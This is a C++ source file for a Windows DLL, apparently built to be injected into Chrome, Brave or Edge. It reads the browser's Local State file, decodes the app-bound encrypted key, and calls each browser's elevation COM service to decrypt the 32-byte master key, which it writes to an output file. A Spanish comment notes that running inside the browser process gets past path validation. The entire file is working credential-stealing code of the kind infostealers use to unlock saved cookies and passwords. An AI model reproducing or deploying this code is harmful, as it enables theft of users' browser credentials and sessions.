#include <windows.h>
#include <objbase.h>
#include <oleauto.h>
#include <cstdint>
#include <cwchar>
#include <cstdio>
#include <cstring>
#include <vector>
#include <string>
#include "abarg.h"

#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")

struct IElevator : public IUnknown {
    virtual HRESULT STDMETHODCALLTYPE RunRecoveryCRXElevated(const WCHAR*, const WCHAR*,
                                                           const WCHAR*, const WCHAR*,
                                                           DWORD, ULONG_PTR*) = 0;
    virtual HRESULT STDMETHODCALLTYPE EncryptData(int, BSTR, BSTR*, DWORD*) = 0;
    virtual HRESULT STDMETHODCALLTYPE DecryptData(BSTR, BSTR*, DWORD*) = 0;
};

struct IEdgeBasePlaceholder : public IUnknown {
    virtual HRESULT STDMETHODCALLTYPE EdgeBase1(void) = 0;
    virtual HRESULT STDMETHODCALLTYPE EdgeBase2(void) = 0;
    virtual HRESULT STDMETHODCALLTYPE EdgeBase3(void) = 0;
};

struct IEdgeElevator : public IEdgeBasePlaceholder {
    virtual HRESULT STDMETHODCALLTYPE RunRecoveryCRXElevated(const WCHAR*, const WCHAR*,
                                                           const WCHAR*, const WCHAR*,
                                                           DWORD, ULONG_PTR*) = 0;
    virtual HRESULT STDMETHODCALLTYPE EncryptData(int, BSTR, BSTR*, DWORD*) = 0;
    virtual HRESULT STDMETHODCALLTYPE DecryptData(BSTR, BSTR*, DWORD*) = 0;
};

BOOL APIENTRY DllMain(HMODULE, DWORD, LPVOID) {
    return TRUE;
}

static int B64V(char c) {
    if (c >= 'A' && c <= 'Z') return c - 'A';
    if (c >= 'a' && c <= 'z') return c - 'a' + 26;
    if (c >= '0' && c <= '9') return c - '0' + 52;
    if (c == '+') return 62;
    if (c == '/') return 63;
    return -1;
}

static bool B64Dec(const std::string& s, std::vector<uint8_t>& o) {
    o.clear();
    int v = 0, bits = 0;
    for (char ch : s) {
        if (ch == '=') break;
        int d = B64V(ch);
        if (d < 0) continue;
        v = (v << 6) | d;
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            o.push_back((uint8_t)(v >> bits));
            v &= (bits == 0) ? 0 : ((1 << bits) - 1);
        }
    }
    return !o.empty();
}

static bool TryClsidStd(const std::vector<uint8_t>& blob, const wchar_t* clsidStr,
                        const wchar_t* iidStr, std::vector<uint8_t>& key, long& hrOut,
                        unsigned long& errOut) {
    CLSID clsid;
    IID iid;
    hrOut = 0;
    errOut = 0;
    if (FAILED(CLSIDFromString(clsidStr, &clsid))) return false;
    if (FAILED(IIDFromString(iidStr, &iid))) return false;
    if (FAILED(CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED))) return false;
    bool ok = false;
    IElevator* p = nullptr;
    HRESULT hc = CoCreateInstance(clsid, nullptr, CLSCTX_LOCAL_SERVER, iid, (void**)&p);
    hrOut = hc;
    if (SUCCEEDED(hc) && p) {
        CoSetProxyBlanket((IUnknown*)p, RPC_C_AUTHN_DEFAULT, RPC_C_AUTHZ_DEFAULT,
                          COLE_DEFAULT_PRINCIPAL, RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                          RPC_C_IMP_LEVEL_IMPERSONATE, nullptr, EOAC_DYNAMIC_CLOAKING);
        BSTR bin = SysAllocStringByteLen((const char*)blob.data(), (UINT)blob.size());
        if (bin) {
            BSTR bout = nullptr;
            DWORD err = 0;
            HRESULT hd = p->DecryptData(bin, &bout, &err);
            hrOut = hd;
            errOut = err;
            if (SUCCEEDED(hd) && bout
                && SysStringByteLen(bout) == 32) {
                key.assign((uint8_t*)bout, (uint8_t*)bout + 32);
                ok = true;
            }
            if (bout) SysFreeString(bout);
            SysFreeString(bin);
        }
        p->Release();
    }
    RevertToSelf();
    CoUninitialize();
    return ok;
}

static bool TryClsidEdge(const std::vector<uint8_t>& blob, const wchar_t* clsidStr,
                         const wchar_t* iidStr, std::vector<uint8_t>& key, long& hrOut,
                         unsigned long& errOut) {
    CLSID clsid;
    IID iid;
    hrOut = 0;
    errOut = 0;
    if (FAILED(CLSIDFromString(clsidStr, &clsid))) return false;
    if (FAILED(IIDFromString(iidStr, &iid))) return false;
    if (FAILED(CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED))) return false;
    bool ok = false;
    IEdgeElevator* p = nullptr;
    HRESULT hc = CoCreateInstance(clsid, nullptr, CLSCTX_LOCAL_SERVER, iid, (void**)&p);
    hrOut = hc;
    if (SUCCEEDED(hc) && p) {
        CoSetProxyBlanket((IUnknown*)p, RPC_C_AUTHN_DEFAULT, RPC_C_AUTHZ_DEFAULT,
                          COLE_DEFAULT_PRINCIPAL, RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                          RPC_C_IMP_LEVEL_IMPERSONATE, nullptr, EOAC_DYNAMIC_CLOAKING);
        BSTR bin = SysAllocStringByteLen((const char*)blob.data(), (UINT)blob.size());
        if (bin) {
            BSTR bout = nullptr;
            DWORD err = 0;
            HRESULT hd = p->DecryptData(bin, &bout, &err);
            hrOut = hd;
            errOut = err;
            if (SUCCEEDED(hd) && bout
                && SysStringByteLen(bout) == 32) {
                key.assign((uint8_t*)bout, (uint8_t*)bout + 32);
                ok = true;
            }
            if (bout) SysFreeString(bout);
            SysFreeString(bin);
        }
        p->Release();
    }
    RevertToSelf();
    CoUninitialize();
    return ok;
}

static bool TryClsid(const std::vector<uint8_t>& blob, const wchar_t* clsidStr,
                     std::vector<uint8_t>& key, long& hrOut, unsigned long& errOut) {
    const wchar_t* kBase = L"{A949CB4E-C4F9-44C4-B213-6BF8AA9AC69C}";
    const wchar_t* kV2 = L"{1BF5208B-295F-4992-B5F4-3A9BB6494838}";
    if (TryClsidStd(blob, clsidStr, kV2, key, hrOut, errOut)) return true;
    return TryClsidStd(blob, clsidStr, kBase, key, hrOut, errOut);
}

static void WriteMark(const wchar_t* mf, char c) {
    if (!mf || !mf[0]) return;
    HANDLE h = CreateFileW(mf, GENERIC_WRITE, FILE_SHARE_READ, nullptr, OPEN_ALWAYS, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE) return;
    SetFilePointer(h, 0, nullptr, FILE_END);
    DWORD w = 0;
    WriteFile(h, &c, 1, &w, nullptr);
    CloseHandle(h);
}

static DWORD RunAbImpl(RemoteArg* a) {
    if (!a) return 0;
    std::wstring ls = std::wstring(a->appDir) + L"\\Local State";
    HANDLE hf = CreateFileW(ls.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                            nullptr, OPEN_EXISTING, 0, nullptr);
    if (hf == INVALID_HANDLE_VALUE) return 0;
    DWORD sz = GetFileSize(hf, nullptr);
    if (sz == INVALID_FILE_SIZE || sz == 0 || sz > 8 * 1024 * 1024) {
        CloseHandle(hf);
        return 0;
    }
    std::string body;
    body.resize(sz);
    DWORD rd = 0;
    if (!ReadFile(hf, body.data(), sz, &rd, nullptr) || rd != sz) {
        CloseHandle(hf);
        return 0;
    }
    CloseHandle(hf);
    {
        char mb[128];
        int ml = 0;
        ml += snprintf(mb + ml, sizeof(mb) - ml, "L%lu:", sz);
        const char* tag2 = "\"app_bound_encrypted_key\":\"";
        size_t f2 = body.find(tag2);
        if (f2 == std::string::npos) {
            ml += snprintf(mb + ml, sizeof(mb) - ml, "N");
        } else {
            f2 += strlen(tag2);
            size_t q2 = body.find('"', f2);
            if (q2 == std::string::npos) {
                ml += snprintf(mb + ml, sizeof(mb) - ml, "Q");
            } else {
                ml += snprintf(mb + ml, sizeof(mb) - ml, "F%zu:%zu:", f2, q2 - f2);
                std::vector<uint8_t> r2;
                const std::string& vv = body.substr(f2, q2 - f2);
                int v = 0, bits = 0;
                for (char ch : vv) {
                    if (ch == '=') break;
                    int dd = B64V(ch);
                    if (dd < 0) continue;
                    v = (v << 6) | dd;
                    bits += 6;
                    if (bits >= 8) {
                        bits -= 8;
                        r2.push_back((uint8_t)(v >> bits));
                        v &= (bits == 0) ? 0 : ((1 << bits) - 1);
                    }
                }
                ml += snprintf(mb + ml, sizeof(mb) - ml, "R%zu:", r2.size());
                if (r2.size() >= 4)
                    ml += snprintf(mb + ml, sizeof(mb) - ml, "%c%c%c%c", r2[0], r2[1],
                                   r2[2], r2[3]);
                else
                    ml += snprintf(mb + ml, sizeof(mb) - ml, "S");
                {
                    std::vector<uint8_t> r3;
                    bool b64ok = B64Dec(body.substr(f2, q2 - f2), r3);
                    ml += snprintf(mb + ml, sizeof(mb) - ml, "|D%d:%zu", b64ok ? 1 : 0,
                                   r3.size());
                    int appbok = (r3.size() >= 4 && memcmp(r3.data(), "APPB", 4) == 0) ? 1 : 0;
                    ml += snprintf(mb + ml, sizeof(mb) - ml, "|A%d", appbok);
                }
            }
        }
        HANDLE mh = CreateFileW(a->markFile, GENERIC_WRITE, FILE_SHARE_READ, nullptr,
                                CREATE_ALWAYS, 0, nullptr);
        if (mh != INVALID_HANDLE_VALUE) {
            DWORD ww = 0;
            WriteFile(mh, mb, ml, &ww, nullptr);
            CloseHandle(mh);
        }
    }
    const char* tag = "\"app_bound_encrypted_key\":\"";
    size_t f = body.find(tag);
    if (f == std::string::npos) return 0;
    f += strlen(tag);
    size_t q = body.find('"', f);
    if (q == std::string::npos) return 0;
    std::vector<uint8_t> raw;
    if (!B64Dec(body.substr(f, q - f), raw)) return 0;
    if (raw.size() < 4 || memcmp(raw.data(), "APPB", 4) != 0) return 0;
    std::vector<uint8_t> blob(raw.begin() + 4, raw.end());
    std::vector<uint8_t> key;
    WriteMark(a->markFile, 'B');
    const wchar_t* chrome = L"{708860E0-F641-4611-8895-7D867DD3675B}";
    const wchar_t* brave = L"{576B31AF-6369-4B6B-8560-E4B203A97A8B}";
    const wchar_t* edge = L"{1FCBE96C-1697-43AF-9140-2897C7C69767}";
    const wchar_t* kEdge = L"{C9C2B807-7731-4F34-81B7-44FF7779522B}";
    const wchar_t* kEdgeV2 = L"{8F7B6792-784D-4047-845D-1782EFBEF205}";
    bool ok = false;
    WriteMark(a->markFile, 'C');
    long hr1 = 0, hr2 = 0;
    unsigned long er1 = 0, er2 = 0;
    // Dentro del proceso del navegador la validacion de ruta pasa: probar Edge
    // con su vtable primero (asi Edge no depende de Brave instalado), y luego
    // Chrome/Brave con IElevator2 + fallback.
    if (TryClsidEdge(blob, edge, kEdgeV2, key, hr1, er1)) ok = true;
    else if (TryClsidEdge(blob, edge, kEdge, key, hr1, er1)) ok = true;
    else if (a->braveFirst) {
        ok = TryClsid(blob, brave, key, hr1, er1) || TryClsid(blob, chrome, key, hr2, er2);
    } else {
        ok = TryClsid(blob, chrome, key, hr1, er1) || TryClsid(blob, brave, key, hr2, er2);
    }
    {
        char hb[64];
        int n = snprintf(hb, sizeof(hb), "H%08lx:%lu/%08lx:%lu", (unsigned long)hr1, er1,
                         (unsigned long)hr2, er2);
        HANDLE hm = CreateFileW(a->markFile, GENERIC_WRITE, FILE_SHARE_READ, nullptr,
                                OPEN_ALWAYS, 0, nullptr);
        if (hm != INVALID_HANDLE_VALUE) {
            SetFilePointer(hm, 0, nullptr, FILE_END);
            DWORD ww = 0;
            WriteFile(hm, hb, n, &ww, nullptr);
            CloseHandle(hm);
        }
    }
    if (!ok || key.size() != 32) return 0;
    HANDLE ho = CreateFileW(a->outFile, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
    if (ho == INVALID_HANDLE_VALUE) return 0;
    DWORD wr = 0;
    bool done = WriteFile(ho, key.data(), 32, &wr, nullptr) && wr == 32;
    CloseHandle(ho);
    if (done) WriteMark(a->markFile, 'K');
    return done ? 1 : 0;
}

extern "C" __declspec(dllexport) DWORD WINAPI RunAb(LPVOID pv) {
    try {
        if (!pv) return 0;
        RemoteArg* a = (RemoteArg*)pv;
        if (wcsnlen(a->appDir, 512) >= 512 || wcsnlen(a->outFile, 512) >= 512) return 0;
        return RunAbImpl(a);
    } catch (...) {
        return 0;
    }
}
